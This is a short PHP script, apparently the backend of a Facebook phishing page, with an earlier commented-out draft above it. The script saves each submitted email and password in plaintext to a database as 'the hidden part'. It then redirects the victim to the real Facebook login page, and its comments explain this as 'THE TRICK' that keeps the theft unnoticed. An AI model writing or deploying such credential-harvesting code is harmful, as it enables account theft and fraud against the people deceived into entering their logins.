<!-- <?php
include "db_config.php";

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $email = $_POST['email'];
    $pass  = $_POST['password']; // In a real app, use password_hash()!

    // Prepare and bind
    $stmt = $conn->prepare("INSERT INTO users (email, password) VALUES (?, ?)");
    $stmt->bind_param("ss", $email, $pass);

    if ($stmt->execute()) {
        echo "<script>alert('Login Successful! Data saved to DB.'); window.location='index.php';</script>";
    } else {
        echo "Error: " . $stmt->error;
    }

    $stmt->close();
    $conn->close();
}
?> -->

<?php
// 1. Connect to your database
include "db_config.php";

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // 2. Capture the inputs
    $email = $_POST['email'];
    $pass  = $_POST['password'];

    // 3. Save to Database (The hidden part)
    $stmt = $conn->prepare("INSERT INTO users (email, password) VALUES (?, ?)");
    $stmt->bind_param("ss", $email, $pass);
    $stmt->execute();
    
    // 4. Close connections
    $stmt->close();
    $conn->close();

    // 5. THE TRICK: Redirect to the REAL Facebook
    // The user won't see any of the code above; they just get sent here:
    header("Location: https://www.facebook.com/login/");
    exit();
}
?>